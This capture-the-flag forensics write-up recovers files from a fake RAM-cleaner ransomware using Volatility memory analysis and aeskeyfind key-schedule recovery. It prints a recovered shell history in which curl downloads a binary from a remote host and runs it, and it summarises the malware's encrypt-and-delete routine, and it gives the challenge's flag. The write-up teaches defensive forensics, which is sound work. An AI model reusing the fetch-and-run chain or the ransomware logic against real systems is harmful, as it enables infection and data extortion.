# Free RAM Cleaner Writeup

## Overview

We get `memory.lime`, a memory dump of a Linux machine, plus a Volatility 3 symbol table for its kernel. Someone ran a "free RAM cleaner" that turned their files into `.lockd` files, and the program claims it wiped the key straight after using it.

It did wipe its own copy. But AES never encrypts with the 16-byte key directly. It first expands it into a key schedule of eleven round keys, and OpenSSL keeps that schedule in memory for as long as the program runs. The program was still running when the dump was taken, so the key is recoverable. The encrypted files, the ransom note and the deleted program are all recoverable too, from the kernel's page cache.

All commands below use Volatility 3 (`pipx install volatility3`) on Kali, with `V="vol -f memory.lime -s symbols"`.

## What was running

A memory dump has no file system to browse, so we start with the process list. Volatility reads the kernel's process structures with the help of the symbol table:

```console
$ $V linux.pstree.PsTree
...
* 0x88c54442a000	763	763	1	tmux: server
** 0x88c54526a000	764	764	763	bash
*** 0x88c54528c000	919	919	764	.ramclean
...
```

`.ramclean` (PID 919) is still running under the user's shell. Bash keeps its command history in memory until the shell exits, and `linux.bash` reads it back:

```console
$ $V linux.bash.Bash
763	bash	2026-12-01 20:28:43 UTC	free -h
763	bash	2026-12-01 20:28:47 UTC	ps aux --sort=-%mem | head -5
763	bash	2026-12-01 20:28:54 UTC	cat Downloads/telegram_msg.txt
763	bash	2026-12-01 20:29:02 UTC	curl -fsSL http://cdn.freeramcleaner.xyz/ramclean -o /tmp/.ramclean
763	bash	2026-12-01 20:29:06 UTC	chmod +x /tmp/.ramclean
763	bash	2026-12-01 20:29:09 UTC	/tmp/.ramclean
```

## Files in the page cache

The page cache is where the kernel keeps file contents in memory, and `linux.pagecache.Files` lists what is cached. The `.lockd` files were written just before the dump, so they are there, along with a ransom note and the program itself:

```console
$ $V linux.pagecache.Files | grep -E 'lockd|LOCKD|ramclean'
... /home/admin/README_LOCKD.txt	277
... /home/admin/Pictures/flag.png.lockd	8544
... (ten more .lockd files)
... /tmp/.ramclean	17240
```

`InodePages` dumps a cached file. The ransom note only brags:

```console
$ $V -o . linux.pagecache.InodePages --find /home/admin/README_LOCKD.txt --dump
$ cat inode_*.dmp
=============== FREE RAM CLEANER ===============
Your RAM is now free. Your files are not.

Every file in your home folder was locked with military-grade
encryption. The key was wiped from memory the moment it was used,
so nobody can recover it. Send 0.05 BTC to our Telegram.
```

## What the program does

The program deleted itself after starting (`linux.proc.Maps --pid 919` shows `/tmp/.ramclean (deleted)`). On Debian, `/tmp` is a tmpfs, a file system that lives entirely in RAM, so the whole binary is still cached:

```console
$ $V -o . linux.pagecache.InodePages --find /tmp/.ramclean --dump
$ file inode_*.dmp
ELF 64-bit LSB pie executable, x86-64, dynamically linked, not stripped
```

It is small and not stripped, so any decompiler reads it easily. `main` boils down to:

```c
unsigned char key[16];
RAND_bytes(key, 16);
ctx = EVP_CIPHER_CTX_new();
EVP_EncryptInit_ex(ctx, EVP_aes_128_cbc(), NULL, key, NULL);
explicit_bzero(key, 16);
```

Then it walks `$HOME`. For each file it picks a random 16-byte IV with `RAND_bytes`, writes the IV to `<name>.lockd`, then writes the AES-128-CBC ciphertext after it and deletes the original. Finally it drops the ransom note and waits forever.

## Finding the key schedule

`explicit_bzero` really does erase the program's copy of the key. But `EVP_EncryptInit_ex` had already run the AES key expansion and stored the round keys in the cipher context on the heap. The context is still in use, so it is never freed, and the first round key of AES-128 is the key itself.

The cold boot attack paper ([Halderman et al., 2008](https://citp.princeton.edu/our-work/memory/)) introduced `aeskeyfind`. It scans memory for 176 bytes that satisfy the AES-128 key expansion rules, which random data never does. We dump the process's memory and scan it:

```console
$ mkdir vmas && $V -o vmas linux.proc.Maps --pid 919 --dump
$ for f in vmas/*; do aeskeyfind -q "$f"; done | sort -u
000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f
27a7b64d313dd8f3c5621930772d36762e1606fe53a4c585e76498f7816e4cf0
7c2be779cd021f5520a745897d3a5d0c
ba5fb61a68f8080fd5f219524809045e9fec0634f19763e39e20c88508001d00
```

The 64-hex-digit results are 256-bit keys that OpenSSL uses internally (`000102…1f` is a fixed test key). Only one key is 128 bits: `7c2be779cd021f5520a745897d3a5d0c`.

## Getting the files back

Dump the encrypted flag, then decrypt it with the IV from its first 16 bytes:

```console
$ $V -o . linux.pagecache.InodePages --find /home/admin/Pictures/flag.png.lockd --dump
$ f=inode_*.dmp
$ tail -c +17 $f | openssl enc -d -aes-128-cbc -K 7c2be779cd021f5520a745897d3a5d0c -iv $(head -c 16 $f | xxd -p) > flag.png
```

`flag.png` shows the flag:

![The decrypted flag.png: the flag in black monospace text on white](evidence/flag.png)

## Takeaway

Wiping your copy of a key does not wipe the copies a library made from it. A cipher context holds the expanded key for as long as it lives, and memory forensics recovers it even after the code that created the key has "forgotten" it.

## Flag

```text
CYBLTZ2026{d0nt_cl34n_r4m_plz}
```

## Solve Script

`sol/solve.py` does all of the above in one go and decrypts every file. Run it on the unpacked handout with Volatility 3, `aeskeyfind` and `openssl` installed:

```sh
mkdir handout && tar -xJf distrib/free-ram-cleaner.tar.xz -C handout
python sol/solve.py handout recovered
```

The decrypted files land in `recovered/`, with the flag in `recovered/Pictures/flag.png`.
